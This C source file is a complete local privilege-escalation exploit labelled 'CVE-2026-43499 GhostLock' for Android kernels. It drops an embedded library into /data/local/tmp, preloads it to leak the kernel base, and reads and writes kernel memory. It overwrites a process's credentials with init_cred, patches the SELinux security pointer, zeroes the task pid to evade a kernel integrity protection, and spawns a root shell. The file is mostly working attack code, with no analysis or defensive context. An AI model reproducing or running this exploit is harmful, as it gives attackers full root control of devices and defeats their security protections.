#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <fcntl.h>
#include <string.h>
#include <dirent.h>
#include <signal.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <errno.h>
#include <stdint.h>
#include <grp.h>

extern const unsigned char jerblob_start[], jerblob_end[];
#define SO_PATH "/data/local/tmp/guard_core.so"
#define LOG_PATH "/data/local/tmp/guard_core.log"
#define INIT_TASK_TASKS_PREV_OFF "36d4c80"
#define INIT_CRED_SEC_OFF "36e4618"
#define INIT_CRED_OFF "36e45a0"
#define ZERO_PTR "ffffff8000000000"

static uint64_t g_base;
static char g_log[1<<20];
static volatile pid_t g_vpid;

static void wrfile(const char *p, const char *s){ int f=open(p,O_WRONLY|O_TRUNC); if(f>=0){ ssize_t r=write(f,s,strlen(s)); (void)r; close(f);} }

static void ensure_core(void){
  size_t sz=(size_t)(jerblob_end-jerblob_start); struct stat st;
  if(stat(SO_PATH,&st)==0 && (size_t)st.st_size==sz) return;
  int sf=open(SO_PATH,O_WRONLY|O_CREAT|O_TRUNC,0644); if(sf<0) return;
  const unsigned char *p=jerblob_start; size_t left=sz;
  while(left){ ssize_t w=write(sf,p,left); if(w<=0) break; p+=w; left-=w; } close(sf); chmod(SO_PATH,0644);
}
static int op(char **envs, int n){
  ensure_core();
  for(int attempt=0; attempt<12; attempt++){
    int lf=open(LOG_PATH,O_WRONLY|O_CREAT|O_TRUNC,0666);
    pid_t c=fork();
    if(c==0){
      if(lf>=0){ dup2(lf,1); dup2(lf,2); if(lf>2) close(lf); }
      int dn=open("/dev/null",O_RDONLY); if(dn>=0){ dup2(dn,0); if(dn>2) close(dn); }
      setenv("LD_PRELOAD",SO_PATH,1); setenv("EXP_LOG","1",1); setenv("EXPLOIT_ATTEMPTS","1",1);
      setenv("JER_NO_TGKILL","1",1); setenv("JER_IGNORE_POISON","1",1); setenv("JER_SLOTWRITE","1",1); setenv("JER_SLOT_ONLY","1",1);
      for(int i=0;i<n;i+=2) setenv(envs[i],envs[i+1],1);
      execl("/system/bin/true","true",(char*)0);
      _exit(127);
    }
    if(lf>=0) close(lf);
    int st=0; waitpid(c,&st,0);
    int f=open(LOG_PATH,O_RDONLY); ssize_t r=0; if(f>=0){ r=read(f,g_log,sizeof(g_log)-1); close(f);} if(r<0) r=0; g_log[r]=0;
    char *p=strstr(g_log,"slide-kaslr-ok");
    if(p){ char *b=strstr(p,"base="); if(b && g_base==0){ g_base=strtoull(b+5,0,16); } }
    if(strstr(g_log,"JER-SLOTWRITE") && strstr(g_log,"main: exploit chain complete") && strstr(g_log,"exploit completed")) return 1;
    usleep(200000);
  }
  return 0;
}

static int kill_cve(void){
  int n=0;
  for(int pass=0; pass<40; pass++){
    n=0;
    DIR *d=opendir("/proc"); if(!d) break;
    struct dirent *e;
    while((e=readdir(d))){
      if(e->d_name[0]<'1'||e->d_name[0]>'9') continue;
      char p[64]; snprintf(p,sizeof p,"/proc/%s/comm",e->d_name);
      int f=open(p,O_RDONLY); if(f<0) continue;
      char b[64]={0}; ssize_t r=read(f,b,sizeof(b)-1); close(f); if(r<=0) continue;
      char *nl=strchr(b,'\n'); if(nl) *nl=0;
      if(!strncmp(b,"cve-exp",7) || !strncmp(b,"cve43499",8)){
        pid_t pid=atoi(e->d_name); if(pid>1 && pid!=getpid()){ if(kill(pid,SIGKILL)==0) n++; }
      }
    }
    closedir(d);
    if(n==0) break;
    usleep(50000);
  }
  usleep(150000);
  return n;
}

static int read_boot_raw(char out[64]){
  int f=open("/proc/sys/kernel/random/boot_id",O_RDONLY); if(f<0) return 0;
  ssize_t r=read(f,out,63); close(f); if(r<=0) return 0; out[r]=0; return 1;
}
static uint64_t parse_uuid64(const char *s){
  unsigned char b[8]; int k=0;
  for(const char *p=s; *p && k<8; p++){
    if(*p=='-'||*p=='\n'||*p=='\r'||*p==' ') continue;
    int hi=-1,lo=-1; char c=*p;
    if(c>='0'&&c<='9') hi=c-'0'; else if(c>='a'&&c<='f') hi=c-'a'+10; else if(c>='A'&&c<='F') hi=c-'A'+10; else continue;
    if(++p){ char d=*p; if(d>='0'&&d<='9') lo=d-'0'; else if(d>='a'&&d<='f') lo=d-'a'+10; else if(d>='A'&&d<='F') lo=d-'A'+10; else break; }
    b[k++]=(unsigned char)((hi<<4)|lo);
  }
  if(k<8) return 0;
  uint64_t v=0; for(int i=7;i>=0;i--) v=(v<<8)|b[i]; return v;
}
static uint64_t read_val(void){ char b[64]; if(!read_boot_raw(b)) return 0; return parse_uuid64(b); }

static void die(const char *s){ printf("[-] %s\n",s); fflush(stdout); if(g_vpid>1){ kill(g_vpid,SIGKILL); waitpid(g_vpid,0,WNOHANG); } exit(1); }

int main(void){
  setbuf(stdout,0);
  printf("============================================\n");
  printf(" CVE-2026-43499 GhostLock Exploit (JER-AN20)\n");
  printf("============================================\n");
  unlink("/data/local/tmp/.nova_ready");
  unlink("/data/local/tmp/.nova_shell_exited");
  printf("[*] preparing kernel tracing...\n");
  wrfile("/sys/kernel/tracing/events/sched/sched_blocked_reason/enable","1");
  wrfile("/sys/kernel/tracing/tracing_on","1");
  int sf=open(SO_PATH,O_WRONLY|O_CREAT|O_TRUNC,0644);
  if(sf<0) die("cannot create core library");
  const unsigned char *p=jerblob_start; size_t left=(size_t)(jerblob_end-jerblob_start);
  while(left){ ssize_t w=write(sf,p,left); if(w<=0) break; p+=w; left-=w; } close(sf); chmod(SO_PATH,0644);
  printf("[*] leaking kernel slide...\n");
  char *a1[]={"JER_VOFF",INIT_TASK_TASKS_PREV_OFF};
  if(!op(a1,2)) die("slide/trigger failed");
  printf("[+] kernel base : 0x%016llx\n",(unsigned long long)g_base);
  printf("[*] reading task list tail...\n");
  kill_cve();
  pid_t vpid=fork();
  if(vpid>0) g_vpid=vpid;
  if(vpid==0){
    setresuid(2000,2000,2000);
    prctl(PR_SET_NAME,"xpl_guard",0,0,0);
    for(;;){ if(getuid()==0) break; usleep(20000); }
    for(;;){ int rf=open("/data/local/tmp/.nova_ready",O_RDONLY); if(rf>=0){ close(rf); break; } usleep(20000); }
    { gid_t gl[16]; int gn=getgroups(16,gl); printf("\n[+] uid=%d euid=%d gid=%d egid=%d",getuid(),geteuid(),getgid(),getegid()); printf(" groups:["); for(int i=0;i<gn;i++) printf("%s%d",i?",":"",(int)gl[i]); printf("]\n"); }
    char ctx[64]={0}; int cf=open("/proc/self/attr/current",O_RDONLY); if(cf>=0){ int cn=read(cf,ctx,63); close(cf); if(cn>0){ char *q=strchr(ctx,'\n'); if(q)*q=0; printf("[*] selinux context: %s\n",ctx); } }
    printf("\n[+] uid=0(root) euid=0(root) - UID root escalation complete!\n");
    printf("[+] launching root shell in a normal-PID child...\n\n");
    pid_t sh=fork();
    if(sh==0){ execl("/system/bin/sh","sh","-i",(char*)0); printf("[-] exec shell failed: %s\n",strerror(errno)); _exit(127); }
    { int dn=open("/dev/null",O_RDWR); if(dn>=0){ dup2(dn,0); dup2(dn,1); dup2(dn,2); if(dn>2) close(dn); } for(int fd=3;fd<256;fd++) close(fd); }
    int sst=0; waitpid(sh,&sst,0);
    int mf=open("/data/local/tmp/.nova_ready",O_WRONLY|O_TRUNC); if(mf>=0){ ssize_t r=write(mf,"EXITED",6); (void)r; close(mf); }
    for(;;) pause();
  }
  uint64_t node=read_val();
  if((node>>48)!=0xffff || (node&7)) die("bad task tail pointer");
  uint64_t task=node-0x538, pidaddr=task+0x640, credaddr=task+0x800;
  printf("[+] target task : 0x%016llx  pid=%d\n",(unsigned long long)task,(int)vpid);

  char hexbuf[8][32];
  snprintf(hexbuf[0],32,"%llx",(unsigned long long)pidaddr);
  char *a2[]={"JER_SLOT_V",hexbuf[0]};
  if(!op(a2,2)) die("read pid failed");
  uint64_t pv=read_val();
  if((uint32_t)pv!=(uint32_t)vpid) die("task mismatch");
  printf("[*] reading cred pointer...\n");
  snprintf(hexbuf[1],32,"%llx",(unsigned long long)credaddr);
  char *a3[]={"JER_SLOT_V",hexbuf[1]};
  if(!op(a3,2)) die("read cred failed");
  uint64_t cred=read_val();
  if((cred>>48)!=0xffff) die("bad cred pointer");
  printf("[+] cred        : 0x%016llx\n",(unsigned long long)cred);
  printf("[*] reading SELinux security blob...\n");
  snprintf(hexbuf[2],32,"%llx",(unsigned long long)(cred+0x78));
  char *a4[]={"JER_SLOT_V",hexbuf[2]};
  if(!op(a4,2)) die("read security failed");
  uint64_t sec=read_val();
  if((sec>>48)!=0xffff) die("bad security pointer");
  printf("[+] security    : 0x%016llx\n",(unsigned long long)sec);
  printf("[*] patching init_cred.security -> shell blob\n");
  snprintf(hexbuf[3],32,"%llx",(unsigned long long)sec);
  snprintf(hexbuf[6],32,"%llx",(unsigned long long)(g_base+0x36e4618ULL));
  char *a5[]={"JER_SLOT_LEFT",hexbuf[6],"JER_SLOT_V",hexbuf[3]};
  if(!op(a5,4)) die("write security failed");
  printf("[+] init_cred.security patched\n");
  printf("[*] fixing security blob exec_sid (collateral repair)\n");
  snprintf(hexbuf[7],32,"%llx",(unsigned long long)(sec+8));
  char *a51[]={"JER_SLOT_LEFT",hexbuf[7],"JER_SLOT_V",ZERO_PTR};
  if(!op(a51,4)) die("repair exec_sid failed");
  printf("[+] exec_sid cleared\n");
  printf("[*] zeroing task->pid (HKIP bypass)\n");
  snprintf(hexbuf[4],32,"%llx",(unsigned long long)pidaddr);
  char *a6[]={"JER_SLOT_LEFT",hexbuf[4],"JER_SLOT_V",ZERO_PTR};
  if(!op(a6,4)) die("write pid failed");
  printf("[+] task->pid = 0\n");
  printf("[*] overwriting task->cred -> &init_cred\n");
  snprintf(hexbuf[5],32,"%llx",(unsigned long long)credaddr);
  char *a7[]={"JER_SLOT_LEFT",hexbuf[5],"JER_VOFF",INIT_CRED_OFF};
  if(!op(a7,4)) die("write cred failed");
  printf("[+] task->cred = &init_cred\n");
  printf("[*] overwriting task->real_cred -> &init_cred\n");
  snprintf(hexbuf[6],32,"%llx",(unsigned long long)(credaddr-8ULL));
  char *a8[]={"JER_SLOT_LEFT",hexbuf[6],"JER_VOFF",INIT_CRED_OFF};
  if(!op(a8,4)) die("write real_cred failed");
  printf("[+] task->real_cred = &init_cred\n");
  printf("[*] repairing init_cred gid/suid/sgid/euid/egid/fsuid/fsgid...\n");
  unsigned long long gaddr = g_base + 0x36e45a0ULL + 8ULL;
  for(int gi=0; gi<7; gi++){
    snprintf(hexbuf[7],32,"%llx", gaddr + (unsigned long long)gi*4ULL);
    char *ar[]={"JER_SLOT_LEFT",hexbuf[7],"JER_SLOT_V",ZERO_PTR};
    if(!op(ar,4)) die("repair gid failed");
  }
  int rf=open("/data/local/tmp/.nova_ready",O_WRONLY|O_CREAT|O_TRUNC,0666); if(rf>=0){ ssize_t r=write(rf,"1",1); (void)r; close(rf);}
  printf("[+] all uid/gid fields now 0 (root), releasing root shell\n");
  for(;;){ int mf=open("/data/local/tmp/.nova_ready",O_RDONLY); if(mf>=0){ char mb[8]={0}; ssize_t rr=read(mf,mb,7); close(mf); if(rr>0 && mb[0]=='E') break; } usleep(100000); }
  printf("[+] normal root shell exited; pid0 guardian still alive (no panic)\n");
  return 0;
}